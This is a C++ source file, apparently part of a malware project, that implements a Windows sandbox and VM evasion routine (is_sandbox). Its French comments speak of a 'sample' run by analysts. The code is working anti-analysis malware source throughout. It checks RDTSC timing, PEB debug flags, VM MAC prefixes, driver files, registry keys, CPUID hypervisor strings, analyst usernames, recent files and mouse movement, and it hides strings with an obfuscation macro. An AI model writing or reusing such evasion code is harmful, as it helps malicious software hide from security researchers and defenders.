// util/sandbox.cpp
#include "sandbox.hpp"
#include "xstr.hpp"
#include <windows.h>
#include <winsock2.h>
#include <iphlpapi.h>
#include <shlobj.h>
#include <tlhelp32.h>
#include <filesystem>
#include <intrin.h>
#include <string>

#pragma comment(lib, "iphlpapi.lib")

namespace fs = std::filesystem;

// ── RDTSC timing ─────────────────────────────────────────────────────────────
static bool check_rdtsc_timing() {
    // Répété 3 fois — un seul sample est trop bruité
    for (int i = 0; i < 3; ++i) {
        ULONGLONG t1 = __rdtsc();
        Sleep(1);
        ULONGLONG t2 = __rdtsc();
        // Sandbox ou émulateur : RDTSC ne progresse pas normalement
        if ((t2 - t1) < 100000ULL) return true;
    }
    return false;
}

// ── Espace disque total ───────────────────────────────────────────────────────
static bool check_disk_total() {
    ULARGE_INTEGER total{};
    GetDiskFreeSpaceExA(XS("C:\\"), nullptr, &total, nullptr);
    // VM typique : disque < 60 GB
    return total.QuadPart < (60ULL * 1024 * 1024 * 1024);
}

// ── Nombre de processus ───────────────────────────────────────────────────────
static bool check_process_count() {
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) return false;
    PROCESSENTRY32 pe; pe.dwSize = sizeof(pe);
    int count = 0;
    if (Process32First(snap, &pe))
        do { count++; } while (Process32Next(snap, &pe));
    CloseHandle(snap);
    // Machine réelle : toujours >50 process au boot
    return count < 50;
}

// ── MAC vendor VM ─────────────────────────────────────────────────────────────
static bool check_mac_vendor() {
    static const BYTE vm_macs[][3] = {
        {0x00,0x0C,0x29}, // VMware
        {0x00,0x50,0x56}, // VMware
        {0x08,0x00,0x27}, // VirtualBox
        {0x00,0x1C,0x42}, // Parallels
        {0x00,0x16,0x3E}, // Xen
        {0x00,0x15,0x5D}, // Hyper-V
        {0x00,0x21,0xF6}, // Virtual Iron
        {0x00,0x14,0x4F}, // VMware (ESX)
    };
    ULONG sz = sizeof(IP_ADAPTER_INFO) * 8;
    std::vector<BYTE> buf(sz);
    if (GetAdaptersInfo(
            reinterpret_cast<IP_ADAPTER_INFO*>(buf.data()), &sz) != NO_ERROR)
        return false;
    auto* adapter = reinterpret_cast<IP_ADAPTER_INFO*>(buf.data());
    while (adapter) {
        for (auto& vm : vm_macs)
            if (adapter->AddressLength >= 3 &&
                memcmp(adapter->Address, vm, 3) == 0)
                return true;
        adapter = adapter->Next;
    }
    return false;
}

// ── Debugger / NtGlobalFlag ───────────────────────────────────────────────────
static bool check_debugger() {
    if (IsDebuggerPresent()) return true;
    // CheckRemoteDebuggerPresent
    BOOL remote = FALSE;
    CheckRemoteDebuggerPresent(GetCurrentProcess(), &remote);
    if (remote) return true;
    // NtGlobalFlag via PEB (0x70 = heap debug flags)
    auto* peb = reinterpret_cast<BYTE*>(__readgsqword(0x60));
    if (*(DWORD*)(peb + 0xBC) == 0x70) return true;
    // Heap flags
    auto* heap = reinterpret_cast<BYTE*>(
        *reinterpret_cast<uintptr_t*>(peb + 0x30));
    if (heap) {
        DWORD flags      = *reinterpret_cast<DWORD*>(heap + 0x40);
        DWORD force_flags= *reinterpret_cast<DWORD*>(heap + 0x44);
        if (flags & ~0x40000062 || force_flags != 0) return true;
    }
    return false;
}

// ── Timing global (VM trop rapide au boot) ────────────────────────────────────
static bool check_uptime() {
    // Sandbox reset la machine et lance le sample immédiatement
    return GetTickCount64() < 5ULL * 60 * 1000;
}

// ── Fichiers drivers VM ───────────────────────────────────────────────────────
static bool check_vm_files() {
    static const char* vm_files[] = {
        "C:\\Windows\\System32\\drivers\\vmmouse.sys",
        "C:\\Windows\\System32\\drivers\\vmhgfs.sys",
        "C:\\Windows\\System32\\drivers\\vboxguest.sys",
        "C:\\Windows\\System32\\drivers\\vboxmouse.sys",
        "C:\\Windows\\System32\\drivers\\VBoxWddm.sys",
        "C:\\Windows\\System32\\drivers\\vboxsf.sys",
        "C:\\Windows\\System32\\drivers\\vboxdrv.sys",
        "C:\\Windows\\System32\\drivers\\vmci.sys",
        "C:\\Windows\\System32\\drivers\\vmrawdsk.sys",
        "C:\\Windows\\System32\\drivers\\vmusbmouse.sys",
        "C:\\Windows\\System32\\drivers\\vsock.sys",
        "C:\\Program Files\\VMware\\VMware Tools\\vmtoolsd.exe",
        "C:\\Program Files\\Oracle\\VirtualBox Guest Additions\\VBoxTray.exe",
        nullptr
    };
    for (int i = 0; vm_files[i]; ++i)
        if (fs::exists(vm_files[i])) return true;
    return false;
}

// ── CPUID hypervisor bit ──────────────────────────────────────────────────────
static bool check_cpuid_hypervisor() {
    int info[4] = {};
    __cpuid(info, 1);
    if (info[2] & (1 << 31)) return true; // hypervisor present bit
    // CPUID 0x40000000 : hypervisor vendor string
    __cpuid(info, 0x40000000);
    // VMware : "VMwareVMware", VBox : "VBoxVBoxVBox"
    char vendor[13] = {};
    memcpy(vendor,     &info[1], 4);
    memcpy(vendor + 4, &info[2], 4);
    memcpy(vendor + 8, &info[3], 4);
    std::string vs(vendor, 12);
    if (vs.find("VMware")   != std::string::npos) return true;
    if (vs.find("VBox")     != std::string::npos) return true;
    if (vs.find("KVMKVMKVM")!= std::string::npos) return true;
    if (vs.find("Microsoft Hv") != std::string::npos) return true;
    return false;
}

// ── Clés de registre VM ───────────────────────────────────────────────────────
static bool check_vm_registry() {
    static const char* vm_keys[] = {
        "SOFTWARE\\VMware, Inc.\\VMware Tools",
        "SOFTWARE\\Oracle\\VirtualBox Guest Additions",
        "SYSTEM\\ControlSet001\\Services\\VBoxGuest",
        "SYSTEM\\ControlSet001\\Services\\vmci",
        "SYSTEM\\ControlSet001\\Services\\vmmouse",
        "HARDWARE\\ACPI\\DSDT\\VBOX__",
        "HARDWARE\\ACPI\\FADT\\VBOX__",
        "HARDWARE\\ACPI\\RSDT\\VBOX__",
        nullptr
    };
    for (int i = 0; vm_keys[i]; ++i) {
        HKEY hk;
        if (RegOpenKeyExA(HKEY_LOCAL_MACHINE, vm_keys[i],
                          0, KEY_READ, &hk) == ERROR_SUCCESS) {
            RegCloseKey(hk);
            return true;
        }
    }
    return false;
}

// ── Username / hostname suspects ──────────────────────────────────────────────
static bool check_suspicious_names() {
    char user[256] = {}, host[256] = {};
    DWORD sz = sizeof(user); GetUserNameA(user, &sz);
    sz = sizeof(host);       GetComputerNameA(host, &sz);
    std::string u = user, h = host;
    for (auto& c : u) c = static_cast<char>(tolower(c));
    for (auto& c : h) c = static_cast<char>(tolower(c));

    static const char* bad[] = {
        "sandbox","malware","virus","sample","test",
        "cuckoo","analysis","wilbert","john","vmware",
        "vbox","virtual","hazard","infected","maltest",
        "klone","sniff","wireshark","fiddler",
        nullptr
    };
    for (int i = 0; bad[i]; ++i)
        if (u.find(bad[i]) != std::string::npos ||
            h.find(bad[i]) != std::string::npos) return true;
    return false;
}

// ── Fichiers récents (activité utilisateur réelle) ────────────────────────────
static bool check_recent_files() {
    char appdata[MAX_PATH];
    SHGetFolderPathA(nullptr, CSIDL_APPDATA, nullptr, 0, appdata);
    fs::path recent = fs::path(appdata).parent_path()
                    / "Roaming\\Microsoft\\Windows\\Recent";
    if (!fs::exists(recent)) return true; // pas de recent = sandbox
    int count = 0;
    std::error_code ec;
    for (auto& e : fs::directory_iterator(recent, ec))
        if (e.is_regular_file()) ++count;
    // Machine réelle : au moins 10 fichiers récents
    return count < 10;
}

// ── Résolution écran ──────────────────────────────────────────────────────────
static bool check_screen_res() {
    return GetSystemMetrics(SM_CXSCREEN) < 800 ||
           GetSystemMetrics(SM_CYSCREEN) < 600;
}

// ── Mouse movement (sandbox = pas de mouvement) ───────────────────────────────
static bool check_mouse_movement() {
    POINT p1, p2;
    GetCursorPos(&p1);
    Sleep(2000);
    GetCursorPos(&p2);
    // Aucun mouvement sur 2 secondes = très suspect
    return (p1.x == p2.x && p1.y == p2.y);
}

// ── Main ──────────────────────────────────────────────────────────────────────
bool is_sandbox() {
    // CPU count
    SYSTEM_INFO si{}; GetSystemInfo(&si);
    if (si.dwNumberOfProcessors < 2) return true;

    // RAM < 2 GB
    MEMORYSTATUSEX ms{}; ms.dwLength = sizeof(ms);
    GlobalMemoryStatusEx(&ms);
    if (ms.ullTotalPhys < 2ULL * 1024 * 1024 * 1024) return true;

    // Espace libre C: < 50 GB
    ULARGE_INTEGER free_b{};
    GetDiskFreeSpaceExA(XS("C:\\"), nullptr, nullptr, &free_b);
    if (free_b.QuadPart < 50ULL * 1024 * 1024 * 1024) return true;

    if (check_uptime())              return true;
    if (check_disk_total())          return true;
    if (check_rdtsc_timing())        return true;
    if (check_process_count())       return true;
    if (check_mac_vendor())          return true;
    if (check_debugger())            return true;
    if (check_vm_files())            return true;
    if (check_cpuid_hypervisor())    return true;
    if (check_vm_registry())         return true;
    if (check_suspicious_names())    return true;
    if (check_recent_files())        return true;
    if (check_screen_res())          return true;
    if (check_mouse_movement())      return true;

    return false;
}